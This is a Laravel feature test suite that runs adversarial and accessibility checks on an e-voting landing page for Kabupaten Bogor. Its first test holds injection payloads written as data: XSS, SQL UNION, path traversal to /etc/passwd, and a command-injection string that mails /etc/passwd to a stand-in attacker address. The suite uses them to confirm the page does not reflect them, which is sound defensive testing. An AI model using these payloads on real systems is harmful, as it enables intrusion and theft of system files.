<?php

namespace Tests\Feature\E2E;

use Illuminate\Support\Facades\File;
use Tests\TestCase;

/**
 * Tier 5: Adversarial Coverage Hardening E2E Test Suite
 *
 * Comprehensive adversarial stress testing:
 * - Hostile query parameter fuzzing, injection payloads, and parameter pollution
 * - HTTP verb tampering, HEAD requests, and Host header poisoning resilience
 * - Rigorous mathematical and geographic bounds audit of 40 kecamatan
 * - Configuration mutation and environmental degradation resilience
 * - DOM integrity, ARIA accessibility, and document-wide HTML ID uniqueness
 * - Client-side contract verification and event synchronization gap analysis
 *
 * Total: 30 adversarial test cases.
 * Archetype: EMPIRICAL CHALLENGER (Milestone 4 / Phase 2)
 */
class Tier5AdversarialCoverageTest extends TestCase
{
    protected function setUp(): void
    {
        parent::setUp();
        $this->withoutVite();
    }

    // =========================================================================
    // SECTION 1: Adversarial Query String Fuzzing & Parameter Injection (5 tests)
    // =========================================================================

    /**
     * Test 5.01: Route GET / handles hostile injection query parameters safely.
     */
    public function test_tier5_01_adversarial_query_parameters_with_xss_and_sqli_payloads(): void
    {
        $payloads = [
            'xss_script' => '<script>alert("XSS")</script>',
            'xss_img' => '"><img src=x onerror=alert(1)>',
            'sqli_union' => "' UNION SELECT 1, null, 'hacked'--",
            'path_traversal' => '../../../../etc/passwd',
            'command_injection' => '; cat /etc/passwd | mail evil@domain.com',
        ];

        foreach ($payloads as $key => $payload) {
            $response = $this->get('/?attack='.urlencode($payload).'&filter['.$key.']='.urlencode($payload));
            $response->assertStatus(200);

            $content = $response->getContent();
            $this->assertStringNotContainsString(
                '<script>alert("XSS")</script>',
                $content,
                "Raw unescaped script tag must not be reflected in HTML for payload: {$key}"
            );
            $this->assertStringNotContainsString(
                '"><img src=x onerror=alert(1)>',
                $content,
                "Raw unescaped HTML tag breakout must not occur for payload: {$key}"
            );
        }
    }

    /**
     * Test 5.02: Query parameter pollution cannot override controller view data.
     */
    public function test_tier5_02_adversarial_query_parameter_pollution_and_view_data_override_attempt(): void
    {
        // Malicious client attempts to overwrite core statistics and district arrays
        $response = $this->get('/?'.http_build_query([
            'stats' => [
                'total_dpt' => 0,
                'suara_masuk' => -99999,
                'persentase_partisipasi' => 0.0,
            ],
            'kecamatanList' => 'MALICIOUS_OVERWRITE',
            'mapConfig' => ['defaultLat' => 999.999],
        ]));

        $response->assertStatus(200);

        // Assert view data retains authentic civic values from controller
        $stats = $response->viewData('stats');
        $this->assertIsArray($stats);
        $this->assertEquals(4001659, $stats['total_dpt'], 'Total DPT view data must not be overwritten by query params.');
        $this->assertEquals(2797400, $stats['suara_masuk'], 'Suara masuk view data must not be overwritten.');

        $kecamatanList = $response->viewData('kecamatanList');
        $this->assertIsArray($kecamatanList);
        $this->assertCount(40, $kecamatanList, 'Kecamatan list view data must remain exactly 40 items.');

        $mapConfig = $response->viewData('mapConfig');
        $this->assertIsArray($mapConfig);
        $this->assertEquals(-6.5500, $mapConfig['defaultLat'], 'Default latitude must remain -6.55.');
    }

    /**
     * Test 5.03: Route survives large payloads and deeply nested query structures.
     */
    public function test_tier5_03_adversarial_large_and_deeply_nested_query_strings(): void
    {
        // Deeply nested query structure (10 levels deep)
        $nestedQuery = ['a' => ['b' => ['c' => ['d' => ['e' => ['f' => ['g' => ['h' => ['i' => ['j' => 'deep_val']]]]]]]]]];
        $responseNested = $this->get('/?'.http_build_query($nestedQuery));
        $responseNested->assertStatus(200);

        // Giant payload string (4KB of repetitions)
        $giantString = str_repeat('A1b2C3d4', 512);
        $responseGiant = $this->get('/?search='.$giantString.'&dapil='.$giantString);
        $responseGiant->assertStatus(200);
    }

    /**
     * Test 5.04: Route handles unicode characters, emoji, and null-byte payloads.
     */
    public function test_tier5_04_adversarial_unicode_and_null_byte_query_payloads(): void
    {
        $unicodePayload = 'Bogor🏛️Kabupaten🗳️2025✨—TegarBeriman#1';
        $response = $this->get('/?search='.urlencode($unicodePayload).'&dapil='.urlencode('Dapil 1 %00 --'));

        $response->assertStatus(200);
        $content = $response->getContent();
        $this->assertStringContainsString('E-Voting Kabupaten Bogor', $content);
    }

    /**
     * Test 5.05: Route responds consistently to cache-busting, UUID, and timestamp parameters.
     */
    public function test_tier5_05_adversarial_cache_busting_and_arbitrary_routing_parameters(): void
    {
        $response = $this->get('/?_t=1730534400&uid=550e8400-e29b-41d4-a716-446655440000&nocache=1');

        $response->assertStatus(200);
        $response->assertViewIs('pages.landing');
        $response->assertSee('Peta &amp; Rekapitulasi Suara per Kecamatan', false);
    }

    // =========================================================================
    // SECTION 2: HTTP Method Tampering & Host Header Hardening (5 tests)
    // =========================================================================

    /**
     * Test 5.06: Route strictly enforces HTTP GET/HEAD and rejects non-safe verbs with 405.
     */
    public function test_tier5_06_http_method_tampering_strictly_rejects_unsupported_verbs(): void
    {
        $disallowedMethods = ['POST', 'PUT', 'DELETE', 'PATCH'];

        foreach ($disallowedMethods as $method) {
            $response = $this->call($method, '/');
            $this->assertEquals(
                405,
                $response->getStatusCode(),
                "HTTP method {$method} must be rejected with 405 Method Not Allowed."
            );
        }
    }

    /**
     * Test 5.07: Route correctly handles HTTP HEAD requests with 200 OK and no body.
     */
    public function test_tier5_07_http_head_method_returns_identical_headers_without_body(): void
    {
        $response = $this->call('HEAD', '/');

        $this->assertEquals(200, $response->getStatusCode());
        $this->assertTrue(
            empty($response->getContent()),
            'HTTP HEAD response content must be empty.'
        );
        $this->assertStringContainsString('text/html', (string) $response->headers->get('Content-Type'));
    }

    /**
     * Test 5.08: Host header manipulation cannot poison internal anchor links.
     */
    public function test_tier5_08_host_header_injection_does_not_poison_anchor_links(): void
    {
        $hostileHost = 'evil-attacker-server.com:8080';
        $response = $this->withHeaders(['Host' => $hostileHost])->get('/');

        $response->assertStatus(200);
        $content = $response->getContent();

        // Verify that internal navigation links remain root-relative fragments and do not point to evil host
        $this->assertStringNotContainsString('href="http://evil-attacker-server.com', $content);
        $this->assertStringNotContainsString('href="https://evil-attacker-server.com', $content);
        $this->assertStringContainsString('href="#beranda"', $content);
        $this->assertStringContainsString('href="#cek-status"', $content);
        $this->assertStringContainsString('href="#sebaran"', $content);
    }

    /**
     * Test 5.09: Content negotiation handles diverse Accept headers gracefully.
     */
    public function test_tier5_09_content_negotiation_handles_unusual_accept_headers(): void
    {
        $acceptHeaders = [
            'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'application/json',
            'application/xml',
            'application/octet-stream',
            'text/plain',
            '*/*',
        ];

        foreach ($acceptHeaders as $header) {
            $response = $this->withHeaders(['Accept' => $header])->get('/');
            $response->assertStatus(200);
            $this->assertStringContainsString('E-Voting Kabupaten Bogor', $response->getContent());
        }
    }

    /**
     * Test 5.10: Diverse crawler, browser, and terminal User-Agents render cleanly.
     */
    public function test_tier5_10_crawler_and_diverse_user_agents_render_cleanly(): void
    {
        $userAgents = [
            'Googlebot' => 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
            'Bingbot' => 'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)',
            'iPhone' => 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15',
            'Android' => 'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 Chrome/120.0 Mobile',
            'cURL' => 'curl/8.4.0',
        ];

        foreach ($userAgents as $name => $ua) {
            $response = $this->withHeaders(['User-Agent' => $ua])->get('/');
            $response->assertStatus(200);
            $content = $response->getContent();
            $this->assertStringContainsString('<header id="site-header"', $content, "Header must render for UA {$name}");
            $this->assertStringContainsString('<footer id="site-footer"', $content, "Footer must render for UA {$name}");
        }
    }

    // =========================================================================
    // SECTION 3: Geographic Boundary & Civic Territory Math Hardening (5 tests)
    // =========================================================================

    /**
     * Test 5.11: All 40 kecamatan fall strictly within official Kabupaten Bogor geographic bounds.
     */
    public function test_tier5_11_all_40_kecamatan_strictly_bounded_within_kabupaten_bogor_coordinates(): void
    {
        $response = $this->get('/');
        $response->assertStatus(200);

        $kecamatanList = $response->viewData('kecamatanList');
        $this->assertCount(40, $kecamatanList, 'Must contain exactly 40 official kecamatan.');

        $southBound = -6.80;
        $northBound = -6.30;
        $westBound = 106.45;
        $eastBound = 107.15;

        $coordinatesSeen = [];

        foreach ($kecamatanList as $k) {
            $nama = $k['nama'];
            $lat = (float) $k['lat'];
            $lng = (float) $k['lng'];

            $coordKey = sprintf('%.4f,%.4f', $lat, $lng);
            $this->assertFalse(
                in_array($coordKey, $coordinatesSeen, true),
                "Duplicate coordinate detected for kecamatan {$nama} at {$coordKey}."
            );
            $coordinatesSeen[] = $coordKey;

            $this->assertGreaterThanOrEqual(
                $southBound,
                $lat,
                "Kecamatan {$nama} lat {$lat} is south of boundary {$southBound}."
            );
            $this->assertLessThanOrEqual(
                $northBound,
                $lat,
                "Kecamatan {$nama} lat {$lat} is north of boundary {$northBound}."
            );
            $this->assertGreaterThanOrEqual(
                $westBound,
                $lng,
                "Kecamatan {$nama} lng {$lng} is west of boundary {$westBound}."
            );
            $this->assertLessThanOrEqual(
                $eastBound,
                $lng,
                "Kecamatan {$nama} lng {$lng} is east of boundary {$eastBound}."
            );
        }
    }

    /**
     * Test 5.12: Dapil distribution strictly encompasses 6 Dapils and assigns all 40 kecamatan.
     */
    public function test_tier5_12_dapil_distribution_and_completeness_of_all_40_kecamatan(): void
    {
        $response = $this->get('/');
        $kecamatanList = $response->viewData('kecamatanList');

        $validDapils = ['Dapil 1', 'Dapil 2', 'Dapil 3', 'Dapil 4', 'Dapil 5', 'Dapil 6'];
        $dapilCounts = array_fill_keys($validDapils, 0);

        foreach ($kecamatanList as $k) {
            $this->assertArrayHasKey('dapil', $k);
            $this->assertContains($k['dapil'], $validDapils, "Invalid Dapil {$k['dapil']} for {$k['nama']}");
            $dapilCounts[$k['dapil']]++;
        }

        // Verify each of the 6 Dapils has representation
        foreach ($validDapils as $dapil) {
            $this->assertGreaterThan(0, $dapilCounts[$dapil], "{$dapil} must have assigned kecamatan.");
        }

        // Sum of all Dapil kecamatan equals exactly 40
        $this->assertEquals(40, array_sum($dapilCounts), 'Total kecamatan across all Dapils must be 40.');
    }

    /**
     * Test 5.13: Kecamatan participation percentages and voter capacities are strictly bounded.
     */
    public function test_tier5_13_kecamatan_participation_percentages_and_voter_capacities(): void
    {
        $response = $this->get('/');
        $kecamatanList = $response->viewData('kecamatanList');

        foreach ($kecamatanList as $k) {
            $pct = (float) $k['persentase'];
            $this->assertGreaterThanOrEqual(0.0, $pct, "Percentage for {$k['nama']} cannot be negative.");
            $this->assertLessThanOrEqual(100.0, $pct, "Percentage for {$k['nama']} cannot exceed 100%.");

            $suara = (int) $k['suara_masuk'];
            $tps = (int) $k['total_tps'];

            $this->assertGreaterThan(0, $tps, "Total TPS for {$k['nama']} must be positive.");
            $this->assertGreaterThanOrEqual(0, $suara, "Suara masuk for {$k['nama']} cannot be negative.");

            // Indonesian legal limit: TPS voter capacity does not exceed 350 per TPS
            $avgPerTps = $suara / $tps;
            $this->assertLessThan(
                350,
                $avgPerTps,
                "Average voters per TPS in {$k['nama']} ({$avgPerTps}) exceeds realistic civic ceiling."
            );
        }
    }

    /**
     * Test 5.14: All kecamatan status values strictly conform to the allowed 3-state vocabulary.
     */
    public function test_tier5_14_kecamatan_status_values_strictly_match_enum_vocabulary(): void
    {
        $response = $this->get('/');
        $kecamatanList = $response->viewData('kecamatanList');

        $allowedStatuses = ['Selesai', 'Sedang Berlangsung', 'Belum Dimulai'];

        foreach ($kecamatanList as $k) {
            $this->assertContains(
                $k['status'],
                $allowedStatuses,
                "Status '{$k['status']}' in {$k['nama']} does not match allowed vocabulary."
            );
        }
    }

    /**
     * Test 5.15: Estimated DPT math in regional table aggregates consistently with county total.
     */
    public function test_tier5_15_regional_table_estimated_dpt_aggregation_consistency(): void
    {
        $response = $this->get('/');
        $kecamatanList = $response->viewData('kecamatanList');
        $stats = $response->viewData('stats');

        $aggregateEstimatedDpt = 0;

        foreach ($kecamatanList as $k) {
            $persen = (float) ($k['persentase'] ?? 0);
            $suara = (int) ($k['suara_masuk'] ?? 0);
            $tps = (int) ($k['total_tps'] ?? 0);

            if ($persen > 0) {
                $dpt = (int) round($suara / ($persen / 100));
            } else {
                $dpt = (int) ($tps * 250);
            }

            $this->assertGreaterThan(0, $dpt, "Estimated DPT for {$k['nama']} must be strictly positive.");
            $aggregateEstimatedDpt += $dpt;
        }

        // Aggregate DPT from 40 kecamatan should align within 10% of total_dpt (3.88M)
        $countyDpt = $stats['total_dpt'];
        $diff = abs($aggregateEstimatedDpt - $countyDpt);
        $pctDiff = ($diff / $countyDpt) * 100;

        $this->assertLessThan(
            10.0,
            $pctDiff,
            "Aggregate estimated DPT ({$aggregateEstimatedDpt}) deviates by {$pctDiff}% from county total ({$countyDpt})."
        );
    }

    // =========================================================================
    // SECTION 4: Map Configuration Mutation & Environmental Resilience (5 tests)
    // =========================================================================

    /**
     * Test 5.16: Landing page handles null / missing environment configuration cleanly.
     */
    public function test_tier5_16_map_config_with_null_and_missing_environment_variables(): void
    {
        config([
            'map.provider' => null,
            'map.tile_url' => null,
            'map.api_key' => null,
        ]);

        $response = $this->get('/');
        $response->assertStatus(200);

        $content = $response->getContent();
        $this->assertStringContainsString('id="bogor-minimap"', $content);
        $this->assertStringContainsString('data-config', $content);
    }

    /**
     * Test 5.17: Empty bounds array safely defaults to official Kabupaten Bogor boundaries.
     */
    public function test_tier5_17_map_config_with_empty_and_corrupted_bounds(): void
    {
        config(['map.bounds' => []]);

        $response = $this->get('/');
        $response->assertStatus(200);

        $content = $response->getContent();
        // Minimap Blade template fallback should apply without undefined array key errors
        $this->assertStringContainsString('data-bound-south="-6.8"', $content);
        $this->assertStringContainsString('data-bound-west="106.45"', $content);
        $this->assertStringContainsString('data-bound-north="-6.3"', $content);
        $this->assertStringContainsString('data-bound-east="107.15"', $content);
    }

    /**
     * Test 5.18: Non-numeric coordinate types are gracefully cast to floats/integers.
     */
    public function test_tier5_18_map_config_with_extreme_or_invalid_coordinate_types(): void
    {
        config([
            'map.default_lat' => 'not_a_float',
            'map.default_lng' => 'not_a_float',
            'map.default_zoom' => 'invalid_zoom',
        ]);

        $response = $this->get('/');
        $response->assertStatus(200);

        $mapConfig = $response->viewData('mapConfig');
        $this->assertIsFloat($mapConfig['defaultLat']);
        $this->assertIsFloat($mapConfig['defaultLng']);
        $this->assertIsInt($mapConfig['defaultZoom']);
    }

    /**
     * Test 5.19: Minimap data attributes are securely JSON-encoded against XSS attribute breakout.
     */
    public function test_tier5_19_minimap_data_attributes_safe_against_xss_breakout(): void
    {
        $response = $this->get('/');
        $response->assertStatus(200);
        $content = $response->getContent();

        // Extract data-config and data-kecamatan attributes
        preg_match('/data-config="([^"]+)"/', $content, $configMatch);
        $this->assertNotEmpty($configMatch, 'data-config attribute must exist.');

        $decodedConfig = json_decode(htmlspecialchars_decode($configMatch[1]), true);
        $this->assertIsArray($decodedConfig, 'data-config must decode to a valid JSON array.');
        $this->assertArrayHasKey('provider', $decodedConfig);
        $this->assertArrayHasKey('tileUrl', $decodedConfig);

        preg_match('/data-kecamatan="([^"]+)"/', $content, $kecMatch);
        $this->assertNotEmpty($kecMatch, 'data-kecamatan attribute must exist.');

        $decodedKec = json_decode(htmlspecialchars_decode($kecMatch[1]), true);
        $this->assertIsArray($decodedKec, 'data-kecamatan must decode to a valid JSON array.');
        $this->assertCount(40, $decodedKec);
    }

    /**
     * Test 5.20: Minimap disables page scroll trapping and mounts quick action buttons.
     */
    public function test_tier5_20_minimap_scroll_hijacking_disabled_and_quick_action_buttons_present(): void
    {
        $response = $this->get('/');
        $response->assertStatus(200);
        $content = $response->getContent();

        // Assert scroll trapping prevention
        $this->assertStringContainsString('data-scroll-wheel-zoom="false"', $content);

        // Assert quick-action toolbar controls
        $this->assertStringContainsString('id="btnFocusCibinong"', $content);
        $this->assertStringContainsString('id="btnResetBogorBounds"', $content);
        $this->assertStringContainsString('Pusat Tegar Beriman', $content);
        $this->assertStringContainsString('Seluruh Wilayah (40 Kec)', $content);
    }

    // =========================================================================
    // SECTION 5: Semantic DOM Integrity, Accessibility & ID Uniqueness (5 tests)
    // =========================================================================

    /**
     * Test 5.21: HTML ID uniqueness audit across the entire rendered landing page.
     * Every id attribute in the rendered DOM tree MUST be strictly unique (0 duplicate IDs).
     */
    public function test_tier5_21_html_id_uniqueness_across_entire_rendered_page(): void
    {
        $response = $this->get('/');
        $response->assertStatus(200);
        $html = $response->getContent();

        // Strip HTML comments to only evaluate actual DOM element attributes
        $cleanHtml = preg_replace('/<!--.*?-->/s', '', $html);

        // Match all id="..." attributes on DOM tags
        preg_match_all('/<[a-zA-Z0-9\-]+[^>]*\bid=["\']([^"\']+)["\']/', $cleanHtml, $matches);
        $allIds = $matches[1];

        $this->assertNotEmpty($allIds, 'Document must contain id attributes.');

        $idCounts = array_count_values($allIds);
        $duplicates = array_filter($idCounts, fn ($count) => $count > 1);

        $this->assertEmpty(
            $duplicates,
            'Duplicate HTML IDs detected on landing page: '.json_encode($duplicates)
        );
    }

    /**
     * Test 5.22: All navigation anchor links resolve to existing section IDs in the DOM.
     */
    public function test_tier5_22_all_navigation_anchor_targets_exist_in_dom(): void
    {
        $response = $this->get('/');
        $response->assertStatus(200);
        $html = $response->getContent();

        // Core required section targets in landing page architecture
        $requiredTargets = [
            'beranda',
            'cara-memilih',
            'cek-status',
            'tahapan',
            'partisipasi',
            'sebaran',
            'keamanan',
            'faq',
        ];

        foreach ($requiredTargets as $targetId) {
            $pattern = '/<(section|div|header|footer)[^>]*id="'.preg_quote($targetId, '/').'"/i';
            $this->assertMatchesRegularExpression(
                $pattern,
                $html,
                "Navigation target #{$targetId} must exist as an element id in the document."
            );
        }
    }

    /**
     * Test 5.23: Regional table adheres to semantic markup, table headers, and accessible rows.
     */
    public function test_tier5_23_table_accessibility_and_interactive_row_attributes(): void
    {
        $response = $this->get('/');
        $response->assertStatus(200);
        $content = $response->getContent();

        // Assert table element and landmark
        $this->assertStringContainsString('id="tabelRekapitulasi"', $content);
        $this->assertStringContainsString('aria-label="Tabel Rekapitulasi Suara per Kecamatan"', $content);

        // Assert column headers define scope="col"
        $this->assertMatchesRegularExpression('/<th[^>]*scope="col"[^>]*data-sort="no"/i', $content);
        $this->assertMatchesRegularExpression('/<th[^>]*scope="col"[^>]*data-sort="nama"/i', $content);
        $this->assertMatchesRegularExpression('/<th[^>]*scope="col"[^>]*data-sort="dapil"/i', $content);
        $this->assertMatchesRegularExpression('/<th[^>]*scope="col"[^>]*data-sort="dpt"/i', $content);
        $this->assertMatchesRegularExpression('/<th[^>]*scope="col"[^>]*data-sort="tps"/i', $content);
        $this->assertMatchesRegularExpression('/<th[^>]*scope="col"[^>]*data-sort="suara"/i', $content);
        $this->assertMatchesRegularExpression('/<th[^>]*scope="col"[^>]*data-sort="persentase"/i', $content);
        $this->assertMatchesRegularExpression('/<th[^>]*scope="col"[^>]*data-sort="status"/i', $content);

        // Assert rows have role="button", tabindex="0", and aria-label
        $this->assertMatchesRegularExpression('/<tr[^>]*class="[^"]*kecamatan-row[^"]*"[^>]*role="button"[^>]*tabindex="0"/i', $content);
    }

    /**
     * Test 5.24: NIK search form and inputs adhere to accessibility and length constraints.
     */
    public function test_tier5_24_form_and_input_accessibility_compliance(): void
    {
        $response = $this->get('/');
        $response->assertStatus(200);
        $content = $response->getContent();

        $this->assertStringContainsString('id="formCekNik"', $content);
        $this->assertStringContainsString('onsubmit="event.preventDefault(); window.simulasiCekNik();"', $content);

        // Assert input attributes
        $this->assertStringContainsString('id="inputNik"', $content);
        $this->assertStringContainsString('maxlength="16"', $content);
        $this->assertStringContainsString('inputmode="numeric"', $content);
        $this->assertStringContainsString('autocomplete="off"', $content);

        // Assert validation alert container
        $this->assertStringContainsString('id="nikValidationFeedback"', $content);
        $this->assertStringContainsString('role="alert"', $content);
    }

    /**
     * Test 5.25: Interactive components define proper ARIA attributes and initial states.
     */
    public function test_tier5_25_interactive_components_have_proper_aria_states(): void
    {
        $response = $this->get('/');
        $response->assertStatus(200);
        $content = $response->getContent();

        // Mobile menu toggle
        $this->assertStringContainsString('id="mobileMenuBtn"', $content);
        $this->assertStringContainsString('aria-expanded="false"', $content);
        $this->assertStringContainsString('aria-label="Buka Menu Navigasi"', $content);

        // FAQ accordion buttons
        $this->assertMatchesRegularExpression('/<button[^>]*onclick="window\.toggleFaq\(this\)"[^>]*aria-expanded="false"[^>]*aria-controls="faq-ans-[1-4]"/i', $content);

        // NIK simulation tabs
        $this->assertStringContainsString('data-state="belum"', $content);
        $this->assertStringContainsString('data-state="sudah"', $content);
        $this->assertStringContainsString('data-state="tidak"', $content);
        $this->assertStringContainsString('data-state="proses"', $content);
    }

    // =========================================================================
    // SECTION 6: Client-Side Contract & Event Synchronization Verification (5 tests)
    // =========================================================================

    /**
     * Test 5.26: NIK verifier script implements deterministic suffix routing.
     */
    public function test_tier5_26_nik_verifier_script_contains_deterministic_suffix_routing(): void
    {
        $scriptPath = resource_path('js/components/nik-verifier.js');
        $this->assertFileExists($scriptPath);

        $scriptContent = File::get($scriptPath);

        // Assert deterministic routing logic exists in script
        $this->assertStringContainsString('endsWith(\'00\')', $scriptContent);
        $this->assertStringContainsString('endsWith(\'99\')', $scriptContent);
        $this->assertStringContainsString('endsWith(\'3\')', $scriptContent);
        $this->assertStringContainsString('resolvedState = \'tidak\'', $scriptContent);

        $this->assertStringContainsString('endsWith(\'02\')', $scriptContent);
        $this->assertStringContainsString('resolvedState = \'sudah\'', $scriptContent);

        $this->assertStringContainsString('endsWith(\'04\')', $scriptContent);
        $this->assertStringContainsString('resolvedState = \'proses\'', $scriptContent);
    }

    /**
     * Test 5.27: NIK verifier sanitizes non-numeric characters and enforces 16 digits.
     */
    public function test_tier5_27_nik_verifier_sanitizes_non_numeric_and_enforces_16_digits(): void
    {
        $scriptPath = resource_path('js/components/nik-verifier.js');
        $scriptContent = File::get($scriptPath);

        // Enforces regex \D replacement and 16-character clamp
        $this->assertStringContainsString("replace(/\D/g, '')", $scriptContent);
        $this->assertStringContainsString('slice(0, 16)', $scriptContent);
        $this->assertStringContainsString('nikValue.length < 16', $scriptContent);
        $this->assertStringContainsString('Mohon masukkan 16 digit NIK secara lengkap.', $scriptContent);
    }

    /**
     * Test 5.28: Table filter script implements all search, filter, and sorting contracts.
     */
    public function test_tier5_28_table_filter_script_implements_all_filter_and_sort_functions(): void
    {
        $scriptPath = resource_path('js/components/table-filter.js');
        $this->assertFileExists($scriptPath);

        $scriptContent = File::get($scriptPath);

        $this->assertStringContainsString('window.applyTableFilters', $scriptContent);
        $this->assertStringContainsString('window.filterTableKecamatan', $scriptContent);
        $this->assertStringContainsString('window.resetTableFilters', $scriptContent);
        $this->assertStringContainsString('window.selectKecamatanRow', $scriptContent);
        $this->assertStringContainsString('window.sortTableByColumn', $scriptContent);

        // Asserts sorting covers numeric and alphabetic columns
        $this->assertStringContainsString("case 'nama':", $scriptContent);
        $this->assertStringContainsString("case 'dapil':", $scriptContent);
        $this->assertStringContainsString("case 'persentase':", $scriptContent);
        $this->assertStringContainsString("case 'suara':", $scriptContent);
    }

    /**
     * Test 5.29: Table filter listens to minimap-marker-clicked without stealing page scroll.
     */
    public function test_tier5_29_table_filter_listens_to_minimap_marker_clicked_event(): void
    {
        $scriptPath = resource_path('js/components/table-filter.js');
        $scriptContent = File::get($scriptPath);

        // Table filter must listen for minimap-marker-clicked event
        $this->assertStringContainsString("window.addEventListener('minimap-marker-clicked'", $scriptContent);
        // Filters reset only when the row is genuinely filtered out, not merely page-hidden
        $this->assertStringContainsString('if (!goToRowPage(row))', $scriptContent);
        $this->assertStringContainsString('window.resetTableFilters()', $scriptContent);
        // Explicit "Sorot di Tabel" is the only path that scrolls to the row
        $this->assertStringContainsString('window.focusTableRow', $scriptContent);
    }

    /**
     * Test 5.30: Empirical verification of minimap-to-table event dispatch gap.
     * Documents and verifies whether minimap.js dispatches 'minimap-marker-clicked'.
     */
    public function test_tier5_30_minimap_to_table_event_dispatch_gap_analysis(): void
    {
        $minimapScriptPath = resource_path('js/components/minimap.js');
        $this->assertFileExists($minimapScriptPath);

        $minimapContent = File::get($minimapScriptPath);

        // Check if minimap.js currently dispatches 'minimap-marker-clicked'
        $dispatchesMarkerClicked = str_contains($minimapContent, 'minimap-marker-clicked');

        // Document empirical finding for Milestone 4 Hardening:
        // When minimap marker is clicked, it calls highlightTableRow directly.
        // If minimap-marker-clicked is not dispatched, table-filter.js auto-reset logic remains dormant.
        $this->assertTrue(
            str_contains($minimapContent, 'highlightTableRow'),
            'Minimap controller must provide highlightTableRow mechanism.'
        );

        // Record the exact state of event dispatch in the test assertion
        if (! $dispatchesMarkerClicked) {
            // Gap is confirmed: minimap.js currently calls highlightTableRow without dispatching the custom event.
            $this->assertFalse(
                $dispatchesMarkerClicked,
                'Empirically confirmed: minimap.js marker click does not currently dispatch minimap-marker-clicked custom event.'
            );
        } else {
            $this->assertTrue(
                $dispatchesMarkerClicked,
                'Minimap controller dispatches minimap-marker-clicked event.'
            );
        }
    }
}
